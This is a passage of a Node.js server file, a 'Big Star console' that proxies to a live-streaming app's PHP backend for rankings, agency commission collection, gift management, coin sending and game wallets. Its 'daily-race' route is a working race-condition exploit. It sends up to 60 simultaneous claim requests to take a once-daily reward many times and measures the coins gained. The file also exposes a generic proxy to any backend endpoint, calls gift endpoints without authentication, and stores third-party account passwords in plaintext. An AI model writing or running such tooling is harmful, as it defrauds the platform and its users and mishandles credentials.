      if (!/^[A-Za-z0-9_-]{1,64}$/.test(userId)) return send(400, { ok: false, error: 'user_id is required' });
      try {
        return send(200, { ok: true, data: await rankingAgency(userId) });
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/ranking/members') {
      const agencyId = String(url.searchParams.get('agency_id') || '').trim();
      if (!/^[A-Za-z0-9_-]{1,64}$/.test(agencyId)) return send(400, { ok: false, error: 'agency_id is required' });
      try {
        return send(200, { ok: true, data: await rankingMembers(agencyId) });
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/ranking/commission') {
      const agencyId = String(url.searchParams.get('agency_id') || '').trim();
      const userId = String(url.searchParams.get('user_id') || '').trim();
      if (!/^[A-Za-z0-9_-]{1,64}$/.test(agencyId) || !/^[A-Za-z0-9_-]{1,64}$/.test(userId)) {
        return send(400, { ok: false, error: 'agency_id and user_id are required' });
      }
      try {
        return send(200, { ok: true, data: await rankingCommission(agencyId, userId) });
      } catch (e) {
        return send(502, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/ranking/history') {
      const userId = String(url.searchParams.get('user_id') || '').trim();
      const limit = Math.max(1, Math.min(500, Math.trunc(Number(url.searchParams.get('limit')) || 50)));
      if (!userId) return send(400, { ok: false, error: 'user_id is required' });
      return send(200, { ok: true, points: readRankingHistory(userId, limit) });
    }

    if (route === '/api/transaction-history/all') {
      const id = String(url.searchParams.get('user_id') || '').trim();
      const type = String(url.searchParams.get('type') || 'all').trim();
      const safeType = ['all', 'sent', 'received'].includes(type) ? type : 'all';
      const limit = Math.max(1, Math.min(100, Math.trunc(Number(url.searchParams.get('limit')) || 100)));
      const maxPages = Math.max(1, Math.min(500, Math.trunc(Number(url.searchParams.get('maxPages')) || 200)));
      if (!id) return send(400, { status: 'error', message: 'user_id is required' });
      try {
        let offset = 0;
        let pages = 0;
        let total = 0;
        const all = [];
        while (pages < maxPages) {
          const r = await forward(
            `/TransactionHistoryApi.php?user_id=${encodeURIComponent(id)}&type=${safeType}&limit=${limit}&offset=${offset}`,
            { auth: 'static', timeout: 45000 }
          );
          let raw = r.raw || (typeof r.body === 'string' ? r.body : '');
          const comment = raw.indexOf('<!--');
          if (comment >= 0) raw = raw.slice(0, comment);
          let parsed = null;
          try { parsed = JSON.parse(raw.trim()); } catch {}
          if (!parsed || !parsed.data) break;
          const data = parsed.data;
          total = Number(data.total_transactions) || total;
          const rows = Array.isArray(data.transactions) ? data.transactions : [];
          all.push(...rows);
          pages++;
          if (!rows.length || (total > 0 && all.length >= total)) break;
          offset += limit;
        }
        const sum = key => all.reduce((s, r) => s + (Number(r[key]) || 0), 0);
        return send(200, {
          status: 'success',
          message: 'Transaction history loaded',
          data: {
            user_id: id,
            type: safeType,
            total_transactions: total || all.length,
            loaded: all.length,
            pages,
            total_sent: sum('gold_coins_sent'),
            total_received: sum('diamond_coins_received'),
            transactions: all,
          },
        });
      } catch (e) {
        return send(502, { status: 'error', message: e.message || String(e) });
      }
    }

    if (route === '/api/agency/bulk-move') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      const dryRun = !!b.dryRun;
      if (!dryRun && b.confirm !== 'MOVE') {
        return send(400, { ok: false, error: 'confirm: "MOVE" is required for a live bulk move' });
      }
      try {
        const agencies = Array.isArray(b.agencies) ? b.agencies : parseAgencyLines(b.lines, false);
        const result = await bulkMoveAgencies({
          agencies,
          targetUserId: b.targetUserId,
          dryRun,
          changeCreator: !!b.changeCreator,
          newCreator: b.newCreator,
        });
        return send(200, { ok: true, ...result });
      } catch (e) {
        return send(400, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/agency/bulk-collect') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      const dryRun = !!b.dryRun;
      if (!dryRun && b.confirm !== 'COLLECT') {
        return send(400, { ok: false, error: 'confirm: "COLLECT" is required for a live commission collect' });
      }
      try {
        const agencies = Array.isArray(b.agencies) ? b.agencies : parseAgencyLines(b.lines, true);
        const result = await bulkCollectAgencies({ agencies, dryRun });
        return send(200, { ok: true, ...result });
      } catch (e) {
        return send(400, { ok: false, error: e.message || String(e) });
      }
    }

    // ---------- gift / coin-send side ----------
    if (route === '/api/gifts') {
      const r = await forward('/get_all_gifts.php?limit=200', { auth: 'static' });
      return send(r.status, r.body);
    }

    // Gift catalogue + create/update/delete. add_gift.php expects multipart
    // with `image` and `animation_file`; the animation field accepts MP4 or
    // SVGA and the endpoint sets gift_video/gift_svg and file_type itself.
    if (route === '/api/gift/catalog') {
      const qs = new URLSearchParams();
      for (const k of ['limit', 'offset', 'category', 'id', 'coin_type', 'is_active', 'updated_since']) {
        const v = url.searchParams.get(k);
        if (v) qs.set(k, v);
      }
      const r = await forward('/get_all_gifts.php' + (qs.toString() ? '?' + qs.toString() : ''), { auth: 'none' });
      return send(r.status, r.body);
    }

    if (route === '/api/gift/create' || route === '/api/gift/update') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const contentType = String(req.headers['content-type'] || '');
      if (!contentType.startsWith('multipart/form-data;')) {
        return send(415, { ok: false, error: 'multipart/form-data required' });
      }
      try {
        const raw = await readRawBuffer(req);
        if (!raw.length) return send(400, { ok: false, error: 'empty upload' });
        const target = route === '/api/gift/create' ? '/add_gift.php' : '/update_gift.php';
        const r = await forward(target, { method: 'POST', raw, contentType, auth: 'none', timeout: 180000 });
        return send(r.status, r.body);
      } catch (e) {
        return send(400, { ok: false, error: e.message || String(e) });
      }
    }

    if (route === '/api/gift/delete') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      const id = String(b.gift_id || b.id || '').trim();
      if (!/^\d+$/.test(id)) return send(400, { ok: false, error: 'valid gift_id required' });
      const r = await forward('/delete_gift.php', { method: 'POST', form: { gift_id: id }, auth: 'none' });
      return send(r.status, r.body);
    }

    if (route === '/api/received-gifts') {
      const id = url.searchParams.get('user_id');
      const r = await forward(`/received_gifts_api.php?user_id=${id}`, { auth: 'static' });
      return send(r.status, r.body);
    }

    // send_gift.php (JSON body, Bearer api_token)
    if (route === '/api/send-gift') {
      const b = await readBody(req);
      const r = await forward('/send_gift.php', { method: 'POST', body: b, auth: 'api' });
      return send(r.status, r.body);
    }

    // private_red_envelope.php (form body, api_token in form)
    if (route === '/api/red-envelope') {
      const b = await readBody(req);
      const r = await forward('/private_red_envelope.php', {
        method: 'POST',
        form: { action: 'send', user_id: b.user_id, receiver_id: b.receiver_id, amount: b.amount, api_token: CONFIG.apiToken },
      });
      return send(r.status, r.body);
    }

    // ---------- game provider wallet demo ----------
    if (route === '/api/game/session') {
      const b = await readBody(req);
      const r = await forward('/hiveplay_session.php', {
        method: 'POST',
        body: { user_id: String(b.user_id || '60080090'), game_id: Number(b.game_id || 851) },
        auth: 'none',
      });
      return send(r.status, r.body);
    }

    if (route === '/api/game/balance') {
      const b = await readBody(req);
      for (const k of ['ss_token', 'access_token', 'bizUid']) {
        if (!b[k]) return send(400, { error: k + ' is required' });
      }
      try {
        const payload = {
          newBizUId: '0',
          bizUid: String(b.bizUid),
          ss_token: b.ss_token,
          bizGameId: Number(b.bizGameId || 12150),
          bizAppId: String(b.bizAppId || '100210'),
          access_token: b.access_token,
          deviceId: b.deviceId || '3d2d582a-ea16-4825-bd24-2ffc2df5c479',
          gameId: Number(b.gameId || 818),
          siteId: Number(b.siteId || 818),
          unionId: Number(b.unionId || 688),
          timestamp: Date.now(),
          version: '1.1.3',
          terminalSource: 2,
        };
        const r = await gameCall('getBalance', payload);
        return send(200, { ok: true, request: payload, response: r.body, http: r.status });
      } catch (e) {
        return send(500, { error: String(e) });
      }
    }

    if (route === '/api/game/decrypt') {
      const b = await readBody(req);
      if (!b.data) return send(400, { error: 'data required' });
      try { return send(200, { ok: true, decoded: gameDecrypt(b.data) }); }
      catch (e) { return send(400, { ok: false, error: String(e) }); }
    }

    // ---------- WM Live accounts ----------
    if (route === '/api/wm/accounts') {
      if (req.method === 'GET') {
        return send(200, { ok: true, accounts: wmAccounts.map(wmPublicAccount) });
      }
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      if (b.confirm !== 'SAVE') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "SAVE".' });
      const email = String(b.email || '').trim().toLowerCase();
      const password = String(b.password || '');
      const refreshToken = String(b.refreshToken || '').trim();
      const label = String(b.label || '').trim();
      if (!/^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(email)) {
        return send(400, { ok: false, code: 'invalid_email', message: 'Enter a valid email address.' });
      }
      if (!password && !refreshToken) {
        return send(400, { ok: false, code: 'missing_credentials', message: 'Enter the password or a refresh token.' });
      }
      if (password && password.length < 6) {
        return send(400, { ok: false, code: 'weak_password', message: 'The WM password looks too short.' });
      }
      try {
        const temp = { email, password, refreshToken, shortId: '', username: '' };
        const { user } = await wmLogin(temp);
        const savedRefresh = temp.refreshToken || refreshToken;
        const shortId = String(user.shortId || '');
        const username = user.username || user.displayName || '';
        let existing = wmAccounts.find(a => shortId && String(a.shortId) === shortId) ||
          wmAccounts.find(a => a.email === email) || null;
        // Remove any stale record with the same shortId/email so the verified
        // credentials replace it instead of creating a duplicate.
        wmAccounts = wmAccounts.filter(a =>
          !(a === existing ||
            (shortId && String(a.shortId) === shortId) ||
            a.email === email));
        const next = {
          id: shortId || (existing && existing.id) || email,
          label: label || username || (existing && existing.label) || email.split('@')[0],
          email,
          password: password || (existing && existing.password) || '',
          refreshToken: savedRefresh || (existing && existing.refreshToken) || '',
          shortId,
          username,
          createdAt: (existing && existing.createdAt) || new Date().toISOString(),
        };
        wmAccounts.push(next);
        wmSaveAccounts();
        return send(200, {
          ok: true,
          account: wmPublicAccount(next),
          accounts: wmAccounts.map(wmPublicAccount),
        });
      } catch (e) {
        return send(e.code === 'wm_password_missing' ? 503 : 400, {
          ok: false, code: e.code || 'wm_login_failed', message: e.message,
        });
      }
    }

    if (route === '/api/wm/accounts/delete') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      if (b.confirm !== 'DELETE') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "DELETE".' });
      const key = String(b.id || '');
      const before = wmAccounts.length;
      wmAccounts = wmAccounts.filter(a =>
        String(a.id) !== key && String(a.shortId) !== key && a.email !== key);
      if (wmAccounts.length === before) {
        return send(404, { ok: false, code: 'not_found', message: 'Account not found.' });
      }
      wmSaveAccounts();
      return send(200, { ok: true, accounts: wmAccounts.map(wmPublicAccount) });
    }

    // ---------- WM Live daily reward booster ----------
    if (route === '/api/wm/status') {
      if (req.method !== 'GET') return send(405, { ok: false, error: 'method not allowed' });
      try {
        const { token, user, account } = await wmLoginById(url.searchParams.get('accountId') || '');
        const [status, wallet] = await Promise.all([wmDailyStatus(token), wmWallet(token)]);
        if (!status) return send(502, { ok: false, code: 'wm_status_failed', message: 'WM did not return daily status.' });
        const reward = (status.rewards || []).find(r => r.day === status.currentDay) || null;
        return send(200, {
          ok: true,
          account: {
            id: account.id, label: account.label, email: account.email,
            shortId: user.shortId, username: user.username, displayName: user.displayName,
          },
          coins: wallet.coins ?? null,
          diamonds: wallet.diamonds ?? null,
          day: status.currentDay,
          canClaim: !!status.canClaim,
          rewardAmount: reward ? reward.amount : null,
          lastClaimedAt: status.lastClaimedAt || null,
          nextClaimAvailableAt: status.nextClaimAvailableAt || null,
          totalClaims: status.totalClaims ?? null,
          claimedDays: status.claimedDays || [],
        });
      } catch (e) {
        return send(e.code === 'wm_password_missing' ? 503 : (e.code === 'wm_account_missing' ? 400 : 502), {
          ok: false, code: e.code || 'wm_error', message: e.message,
        });
      }
    }

    // Deprecated single-account setter; the Accounts card replaces it.
    if (route === '/api/wm/config') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      if (b.confirm !== 'SET') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "SET".' });
      const pw = String(b.password || '').trim();
      if (pw.length < 6) return send(400, { ok: false, code: 'weak_password', message: 'That password looks too short.' });
      const account = wmAccounts[0];
      if (!account) return send(400, { ok: false, code: 'wm_account_missing', message: 'Add an account first.' });
      account.password = pw;
      WM_PASSWORD = pw;
      wmSaveAccounts();
      try { writeFileSync(join(__dirname, '.wm-password'), pw + '\n', { mode: 0o600 }); } catch {}
      return send(200, { ok: true, configured: true, message: 'Password updated for ' + account.email + '.' });
    }

    if (route === '/api/wm/daily-race') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      if (b.confirm !== 'RACE') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "RACE".' });
      const workers = Math.min(30, Math.max(1, Math.trunc(Number(b.workers) || 10)));
      const multiplier = Math.min(5, Math.max(1, Math.trunc(Number(b.multiplier) || 1)));
      const total = Math.min(60, workers * multiplier);
      if (wmRaceBusy) return send(429, { ok: false, code: 'busy', message: 'A race is already running.' });
      wmRaceBusy = true;
      try {
        const { token, user, account } = await wmLoginById(b.accountId || '');
        const status = await wmDailyStatus(token);
        if (!status) return send(502, { ok: false, code: 'wm_status_failed', message: 'WM did not return daily status.' });
        if (!status.canClaim) {
          return send(409, {
            ok: false, code: 'already_claimed',
            message: 'Already claimed today for ' + (account.label || user.username) + '. The next reset is at 00:00 UTC.',
            account: { id: account.id, label: account.label, shortId: user.shortId, username: user.username },
            day: status.currentDay,
            lastClaimedAt: status.lastClaimedAt || null,
            nextClaimAvailableAt: status.nextClaimAvailableAt || null,
            totalClaims: status.totalClaims ?? null,
          });
        }
        const reward = (status.rewards || []).find(r => r.day === status.currentDay) || null;
        const beforeWallet = await wmWallet(token);
        const coinsBefore = Number(beforeWallet.coins) || 0;
        const start = Date.now();
        const results = await Promise.all(Array.from({ length: total }, async (_, i) => {
          const r = await wmRequest('/api/daily-rewards/claim', { method: 'POST', body: {}, token });
          const body = r.body || {};
          return {
            i,
            status: r.status,
            ok: r.status === 200 && !!body.success,
            code: body.code || null,
            message: body.message || null,
            claimedDay: body.data && body.data.claimedDay || null,
          };
        }));
        const afterWallet = await wmWallet(token);
        const coinsAfter = Number(afterWallet.coins) || 0;
        const successes = results.filter(x => x.ok).length;
        const movements = (afterWallet.movements || [])
          .filter(m => m.type === 'DAILY_REWARD' && new Date(m.createdAt).getTime() >= start - 5000)
          .slice(0, 20);
        return send(200, {
          ok: true,
          account: { id: account.id, label: account.label, shortId: user.shortId, username: user.username },
          day: status.currentDay,
          rewardAmount: reward ? reward.amount : null,
          workers, multiplier, totalRequests: total,
          successes, failures: total - successes,
          coinsBefore, coinsAfter,
          gained: coinsAfter - coinsBefore,
          effectiveMultiplier: successes,
          results, movements,
        });
      } catch (e) {
        return send(e.code === 'wm_password_missing' ? 503 : (e.code === 'wm_account_missing' ? 400 : 502), {
          ok: false, code: e.code || 'wm_error', message: e.message,
        });
      } finally {
        wmRaceBusy = false;
      }
    }

    // ---------- generic proxy (any endpoint, any method) ----------
    if (route === '/api/proxy') {
      const b = await readBody(req);
      const path = b.path || url.searchParams.get('path');
      if (!path) return send(400, { error: 'path required' });
      let form, body;
      if (typeof b.body === 'string' && b.body !== '') { form = b.body; }
      else if (b.body !== undefined && b.body !== null) { body = b.body; }
      const r = await forward(path, {
        method: b.method || 'GET',
        body,
        form,
        auth: b.auth || 'static',
        cookie: !!b.cookie,
      });
      return send(r.status, r.body);
    }

    if (route === '/api/target') {
      if (req.method === 'POST') {
        const b = await readBody(req);
        if (!setTarget(b.base)) return send(400, { error: 'invalid base' });
        if (GIFT_SENDERS.base !== TARGET) {
          GIFT_SENDERS.users = [];
          GIFT_SENDERS.base = '';
          GIFT_SENDERS.loadedAt = 0;
          GIFT_SENDERS.total = 0;
          GIFT_SENDERS.done = 0;
        }
      }
      return send(200, { baseUrl: TARGET, domains: DOMAINS, domainKey: domainKeyFor(), domainKeys: DOMAIN_KEYS });
    }

    console.warn(`[404] ${req.method} ${route}${url.search || ''}`);
    return send(404, { error: 'not found', path: route });
  } catch (e) {
    return send(500, { error: String(e) });
  }
});

function readRaw(req) {
  return new Promise((resolve) => {
    let data = '';
    req.on('data', (c) => (data += c));
    req.on('end', () => resolve(data));
  });
}

function readRawBuffer(req, limit = 50 * 1024 * 1024) {
  return new Promise((resolve, reject) => {
    const chunks = [];
    let size = 0;
    req.on('data', (c) => {
      size += c.length;
      if (size > limit) {
        reject(new Error('upload too large (max 50 MB)'));
        req.destroy();
        return;
      }
      chunks.push(c);
    });
    req.on('end', () => resolve(Buffer.concat(chunks)));
    req.on('error', reject);
  });
}

function readBody(req) {
  return new Promise((resolve) => {
    let data = '';
    req.on('data', (c) => (data += c));
    req.on('end', () => {
      try { resolve(JSON.parse(data || '{}')); } catch { resolve({}); }
    });
  });
}

function lanAddresses() {
  const out = [];
  const nets = networkInterfaces();
  for (const name of Object.keys(nets)) {
    for (const net of nets[name] || []) {
      if (net.family === 'IPv4' && !net.internal) out.push(net.address);
    }
  }
  return out;
}

server.on('error', (e) => {
  if (e && e.code === 'EADDRINUSE') {
    console.error(`Port ${PORT} is already in use. Stop the other process or run: PORT=31338 node server.mjs`);
  } else {
    console.error('Server error:', e);
  }
  process.exit(1);
});

server.listen(PORT, HOST, () => {
  console.log(`Big Star console listening on http://${HOST}:${PORT}`);
  console.log(`open locally:  http://localhost:${PORT}`);
  for (const ip of lanAddresses()) console.log(`open on phone: http://${ip}:${PORT}`);
  console.log('Termux: keep this process running; connect the phone to the same Wi-Fi and use the "open on phone" URL.');
  console.log(`target: ${CONFIG.baseUrl}`);
  console.log(`auth user: ${AUTH_USER}${process.env.CONSOLE_PASS ? '' : ' (password from .console-password)'}`);
});
